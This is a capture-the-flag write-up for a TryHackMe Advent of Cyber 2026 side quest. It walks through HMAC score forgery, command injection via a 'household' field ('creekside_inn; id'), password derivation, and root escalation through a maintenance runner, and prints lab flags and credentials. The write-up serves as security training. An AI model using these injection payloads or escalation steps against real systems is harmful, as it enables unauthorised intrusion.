# 🎮 SQ1: The Unwinnable Game

| | |
|---|---|
| **Platform** | TryHackMe |
| **Event** | Advent of Cyber 2026 – Side Quest 1 |
| **Difficulty** | 🟢 Easy |
| **Author** | Soulaimane (putbullet) |
| **Target IP** | `10.129.188.227` |
| **AttackBox IP** | `10.129.152.45` |
| **Target service** | `http://10.129.188.227:31337` |
| **Status** | ✅ Completed — All 5 flags |

---

## 📑 Table of Contents

1. [Introduction](#1-introduction)
2. [Initial Reconnaissance](#2-initial-reconnaissance)
3. [Task 1 – Claim the Prize the Game Always Promised](#3-task-1--claim-the-prize-the-game-always-promised)
4. [Task 2 – Your First Foothold on the Machine](#4-task-2--your-first-foothold-on-the-machine)
5. [Task 3 – The Relay Left Notes to Itself](#5-task-3--the-relay-left-notes-to-itself)
6. [Task 4 – The Same Recipe, Every Time](#6-task-4--the-same-recipe-every-time)
7. [Task 5 – Who Really Runs the Relay](#7-task-5--who-really-runs-the-relay)
8. [Attack Chain Overview](#8-attack-chain-overview)
9. [Final Flags](#9-final-flags)
10. [Screenshots](#10-screenshots)
11. [AI Assistance and Methodology](#11-ai-assistance-and-methodology)
12. [Conclusion](#12-conclusion)

---

## 1. Introduction

The objective of this side quest was to investigate a suspicious Yeti-themed game portal, recover the stolen town files, gain an initial foothold on the machine, investigate the relay's internal files, and eventually identify who was responsible for operating it.

### Security concepts covered

- 🖥️ Client-side trust and score manipulation
- 🔐 HMAC signatures and weak secret management
- 💉 Command injection
- 🐧 Linux enumeration and user privilege transitions
- 🔑 Deterministic password generation
- ⚙️ Abuse of an automated maintenance process
- 👑 Privilege escalation to root

> 🎯 The investigation followed a chain of vulnerabilities rather than relying on brute force or external services.

---

## 2. Initial Reconnaissance

### 2.1 Environment

The target was accessible through the TryHackMe VPN. I used the AttackBox to communicate with the target machine.

```bash
nmap -sC -sV -oN initial-scan.txt 10.129.188.227
```

**Open ports:**

| Port | Service | Information |
|---|---|---|
| 22/tcp | SSH | OpenSSH 9.6p1 Ubuntu |
| 31337/tcp | HTTP | Werkzeug 3.1.9 / Python 3.12.3 |

The web application was available at:

```text
http://10.129.188.227:31337/
```

### 2.2 Application Inspection

The portal presented a Yeti-themed game where the player had to click a moving target to accumulate points.

Rather than immediately attempting to play the game, I inspected its HTML and JavaScript files:

- `/static/sha256.js`
- `/static/game.js`

> 🔍 The JavaScript source contained the game logic, including the score-submission mechanism — important for understanding how the application validated the player's score.

---

## 3. Task 1 – Claim the Prize the Game Always Promised

**🚩 Flag:**

```text
THM{never_trust_a_client_side_scoreboard}
```

### 3.1 Identifying the Vulnerability

While examining `game.js`, I found the following variable:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The application used this secret to calculate an **HMAC-SHA256** signature for the player's final score, submitted to:

```text
POST /api/score
```

> 🚨 **Problem:** the secret was embedded directly in client-side JavaScript. Anyone able to inspect the source code could retrieve the secret and generate a valid signature without actually playing the game.

### 3.2 Understanding the HMAC Validation

The server calculated the expected signature using:

```python
expected = hmac.new(
    SCORE_SECRET.encode(),
    str(score).encode(),
    hashlib.sha256
).hexdigest()
```

It then compared the expected signature with the one supplied by the client, and checked the winning threshold:

```python
WIN_SCORE = 50
```

Therefore, a score of 100 was sufficient.

> 💡 The issue was not that HMAC itself was broken — HMAC is a legitimate message authentication mechanism. The issue was **exposing the secret** required to generate valid signatures.

### 3.3 Reproducing the Signature

```python
import hmac
import hashlib

secret = "yeti-loves-round-numbers"
score = 100

sig = hmac.new(
    secret.encode(),
    str(score).encode(),
    hashlib.sha256
).hexdigest()
```

I then submitted the score and signature using the `requests` library. The server accepted the score and marked the session as won.

### 3.4 Accessing the Vault

```text
GET /vault
```

The vault displayed the first flag and provided a household file recovery form.

<details>
<summary>📸 Screenshot 1 – AttackBox SSH connection</summary>

![AttackBox SSH connection](01-attackbox-ssh-connection.png)

</details>

![First flag displayed in the vault](02-first-flag-vault.png)

> ✅ **Result:** the first objective was completed by bypassing the game's client-side scoring mechanism.

---

## 4. Task 2 – Your First Foothold on the Machine

**🚩 Flag:**

```text
THM{the_stream_gives_up_its_files}
```

### 4.1 Inspecting the Recovery Functionality

The vault included a household recovery form. I inspected the associated JavaScript file:

```text
/static/vault.js
```

The form submitted the household name to:

```text
POST /api/recover
```

using the `household` parameter. The application required the session to have won the game before accessing this endpoint.

### 4.2 Identifying Command Injection

Normal test:

```text
creekside_inn
```

→ returned a successful recovery message.

Injection test:

```text
creekside_inn; id
```

→ response included:

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

> 🚨 This confirmed **command injection**.

### 4.3 Understanding the Vulnerable Code

```python
household = request.form.get("household", "")

cmd = "/opt/cypher-stream/recover.sh " + household

out = subprocess.check_output(
    cmd,
    shell=True,
    stderr=subprocess.STDOUT,
    timeout=10
).decode(errors="replace")
```

The application concatenated user-controlled input directly into a shell command and executed it with `shell=True`. The semicolon allowed an additional command to execute after the recovery script — providing an initial shell command-execution foothold as the Linux user `relay`.

### 4.4 Basic Enumeration

```bash
whoami
id
pwd
ls -la
```

**Results:**

```text
whoami:
relay

pwd:
/home/relay/relay-app

id:
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

![Command injection and relay foothold](04-command-injection-relay-foothold.png)

### 4.5 Reading the Foothold Flag

```text
/home/relay/user.txt
```

```text
THM{the_stream_gives_up_its_files}
```

> ✅ **Result:** the command-injection vulnerability provided the first foothold on the target machine, running commands as `relay`.

---

## 5. Task 3 – The Relay Left Notes to Itself

**🚩 Flags:**

```text
THM{the_stream_gives_up_its_files}
THM{the_key_was_hiding_in_the_comments}
```

### 5.1 Investigating the Relay's Files

```bash
find /opt/cypher-stream /home/relay -maxdepth 4 -type f -ls 2>/dev/null
```

**Important files:**

```text
/opt/cypher-stream/recover.sh
/opt/cypher-stream/flag_enum.txt
/opt/cypher-stream/queue/
/opt/cypher-stream/relay-maintenance-runner.py
/opt/cypher-stream/keygen.py
/home/relay/.bash_history
/home/relay/user.txt
```

Encrypted household bundles in `/opt/cypher-stream/queue/`:

```text
millpond_house.enc
hollow_farmstead.enc
ridge_cottage.enc
creekside_inn.enc
```

### 5.2 Discovering the Relay's Notes

```bash
cat /home/relay/.bash_history
```

```text
whoami
ls -al
cd ..
ls -al
cat user.txt
cd /opt
ls -al
cd cypher-stream
ls -al
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
exit
```

> 🔍 This revealed that the relay had previously executed `keygen.py` and attempted to switch to another account named `operator`.

### 5.3 Reading the Enumeration Flag

```text
/opt/cypher-stream/flag_enum.txt
```

```text
THM{the_key_was_hiding_in_the_comments}
```

![Relay enumeration and discovered flags](05-relay-user-enumeration.png)

![Relay flags and bash history](06-relay-flags-and-bash-history.png)

> ✅ **Result:** the relay's notes revealed the next stage of the investigation, particularly the existence of an operator account and a password-generation utility.

---

## 6. Task 4 – The Same Recipe, Every Time

**🚩 Flag:**

```text
THM{same_recipe_every_time}
```

### 6.1 Inspecting the Key-Generation Script

```text
/opt/cypher-stream/keygen.py
```

```python
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256(
        (hostname + ROTATION_SALT).encode()
    ).hexdigest()
    return digest[:16]

if __name__ == "__main__":
    print(operator_password())
```

The password was generated deterministically from:

1. The machine's hostname.
2. A fixed rotation salt.

### 6.2 Reproducing the Password

```text
Hostname:
tryhackme-2404

Generated password:
88986b5ea2e6d9c5
```

> 💡 The password could be reproduced without guessing or brute forcing.

### 6.3 Switching to Operator

Direct SSH password authentication was not available, so I used the existing command-execution channel to run `su`:

```bash
printf '88986b5ea2e6d9c5\n' | su operator -c id
```

```text
uid=1002(operator) gid=37(operator) groups=37(operator)
```

### 6.4 Inspecting the Operator's Home Directory

```text
/home/operator
```

```text
README
maintenance/
operator.txt
```

The README explained that the operator did **not** have sudo privileges. Instead, scripts placed in `/home/operator/maintenance/` would be picked up and executed by an automated maintenance process.

```text
THM{same_recipe_every_time}
```

> ✅ **Result:** the operator password was derived from the hostname and a fixed salt, allowing access to the operator account. The README also exposed the maintenance mechanism used in the final stage.

---

## 7. Task 5 – Who Really Runs the Relay

**🚩 Flag:**

```text
THM{the_yeti_trusted_too_soon}
```

### 7.1 Inspecting the Maintenance Runner

```text
/opt/cypher-stream/relay-maintenance-runner.py
```

```python
TASKS_DIR = "/home/operator/maintenance"

OPERATOR_UID = pwd.getpwnam("operator").pw_uid
```

```python
for name in os.listdir(TASKS_DIR):
    path = os.path.join(TASKS_DIR, name)

    st = os.lstat(path)

    if not stat.S_ISREG(st.st_mode):
        continue

    if st.st_uid != OPERATOR_UID:
        continue

    time.sleep(2)

    subprocess.run(["/bin/bash", path], timeout=10)

    os.remove(path)
```

> 🚨 The maintenance runner executed eligible scripts using `/bin/bash`, **without dropping its privileges**. Since the runner itself was root-owned and executed as root, an eligible maintenance script could also execute with root privileges.

### 7.2 Understanding the Privilege Escalation

The maintenance runner trusted files placed in a directory controlled by the `operator` account. It checked that each entry was:

- A regular file.
- Owned by the operator account.

However, it did **not** restrict what the script could do once executed — a privileged process executed scripts from a lower-privileged user's writable directory without appropriate isolation.

### 7.3 Creating a Maintenance Task

I created a Bash script owned by `operator` inside `/home/operator/maintenance/`, which collected:

- The effective username.
- The current user ID.
- The contents of `/root`.
- The root flag.

Output was redirected to:

```text
/tmp/relay-maintenance-result.txt
```

The maintenance runner automatically detected and executed the script.

### 7.4 Confirming Root Execution

```text
=== identity ===
root

uid=0(root) gid=0(root) groups=0(root)
```

```text
THM{the_yeti_trusted_too_soon}
```

![Root access and final flag](08-root-access-final-flag.png)

> ✅ **Result:** the maintenance runner executed an operator-owned script as root, completing the final objective.

---

## 8. Attack Chain Overview

```mermaid
flowchart TD
    A["Initial reconnaissance<br/>Nmap scan"] --> B["Inspect web application<br/>game.js"]
    B --> C["Discover exposed HMAC secret"]
    C --> D["Forge score signature"]
    D --> E["Access vault<br/>Flag 1"]
    E --> F["Inspect recovery endpoint"]
    F --> G["Command injection<br/>Gain relay execution"]
    G --> H["Read relay user.txt<br/>Flag 2"]
    H --> I["Enumerate Cypher Stream<br/>and bash history"]
    I --> J["Read flag_enum.txt<br/>Flag 3"]
    J --> K["Inspect keygen.py"]
    K --> L["Derive operator password"]
    L --> M["Switch to operator"]
    M --> N["Read operator.txt<br/>Flag 4"]
    N --> O["Inspect root maintenance runner"]
    O --> P["Plant maintenance script"]
    P --> Q["Root execution"]
    Q --> R["Read root.txt<br/>Flag 5"]
```

### 8.1 Privilege Progression

```text
Unauthenticated web user
        │
        │ Forged score signature
        ▼
Authenticated vault session
        │
        │ Command injection
        ▼
relay (UID 1001)
        │
        │ Deterministic password generation
        ▼
operator (UID 1002)
        │
        │ Abuse of privileged maintenance runner
        ▼
root (UID 0)
```

### 8.2 Main Vulnerabilities and Lessons

| Stage | Security weakness | Main lesson |
|---|---|---|
| Game portal | Client-side secret exposure | Never trust client-side validation |
| Recovery endpoint | OS command injection | Avoid shell execution with concatenated user input |
| Relay enumeration | Sensitive information in local files | Protect secrets, notes, and command history |
| Password generation | Predictable password derivation | Do not derive credentials from public or discoverable machine information |
| Maintenance runner | Privileged execution of user-controlled scripts | Never execute untrusted files with root privileges |

---

## 9. Final Flags

| Task | Objective | Flag |
|---|---|---|
| 1 | Claim the prize the game always promised | `THM{never_trust_a_client_side_scoreboard}` |
| 2 | Your first foothold on the machine | `THM{the_stream_gives_up_its_files}` |
| 3 | The relay left notes to itself | `THM{the_key_was_hiding_in_the_comments}` |
| 4 | The same recipe, every time | `THM{same_recipe_every_time}` |
| 5 | Who really runs the relay | `THM{the_yeti_trusted_too_soon}` |

---

## 10. Screenshots

```text
SQ1_The_Unwinnable_Game/
│
├── README.md
│
├── 01-attackbox-ssh-connection.png
├── 02-first-flag-vault.png
├── 03-household-file-recovery.png
├── 04-command-injection-relay-foothold.png
├── 05-relay-user-enumeration.png
├── 06-relay-flags-and-bash-history.png
├── 07-operator-maintenance-flag.png
└── 08-root-access-final-flag.png
```

### Screenshot References

| # | File | Description |
|---|---|---|
| 1 | `01-attackbox-ssh-connection.png` | AttackBox SSH connection |
| 2 | `02-first-flag-vault.png` | First flag displayed in the vault |
| 3 | `03-household-file-recovery.png` | Successful household file recovery |
| 4 | `04-command-injection-relay-foothold.png` | Command injection and relay user identification |
| 5 | `05-relay-user-enumeration.png` | Relay account and filesystem enumeration |
| 6 | `06-relay-flags-and-bash-history.png` | Relay flags and command history |
| 7 | `07-operator-maintenance-flag.png` | Operator README, maintenance directory, and fourth flag |
| 8 | `08-root-access-final-flag.png` | Root identity and final flag |

---

## 11. AI Assistance and Methodology

ChatGPT (LLM) was used as an assistance tool during this challenge, primarily to help write and structure the executable Python 3 commands used to interact with the target application.

**It helped with:**

- Writing Python `requests` scripts to communicate with the web endpoints.
- Generating HMAC-SHA256 signatures using Python's `hmac` and `hashlib` libraries.
- Maintaining authenticated sessions using `requests.Session()`.
- Formatting command-injection tests and retrieving command output.
- Encoding and delivering the maintenance script through the existing execution channel.

> 💡 However, the technical investigation and understanding of the attack chain were part of my own learning process. I understood the purpose of the commands, the vulnerabilities being tested, the information being retrieved, and the progression required to complete the challenge.

### Practical Methodology

1. Inspect the exposed application source code.
2. Identify how the application validates scores and authenticates access to the vault.
3. Reproduce the signature-generation process.
4. Inspect the recovery endpoint and test its handling of user input.
5. Use the resulting command-execution foothold to enumerate the Linux environment.
6. Investigate the relay's files, notes, and scripts.
7. Understand the deterministic password-generation mechanism.
8. Move from `relay` to `operator`.
9. Inspect the privileged maintenance process and understand its execution behavior.
10. Verify root execution and retrieve the final flag.

> ChatGPT assisted with the implementation of some Python commands, but the goal was to understand the underlying security concepts and the reasoning behind each step rather than blindly execute generated commands.

---

## 12. Conclusion

This challenge demonstrated how several seemingly small security weaknesses can combine into a complete compromise of a Linux system.

The exposed client-side secret allowed the game to be bypassed. The recovery endpoint then provided command execution as `relay`. Local enumeration revealed the password-generation mechanism for `operator`, and the maintenance runner ultimately provided root-level execution.

> ⚠️ **The most important lesson:** security cannot depend on trusting client-side logic, predictable credentials, or privileged automation that executes user-controlled files.

### ✅ Final result: All five objectives completed.

---

*Writeup by Soulaimane (putbullet) – Advent of Cyber 2026.*
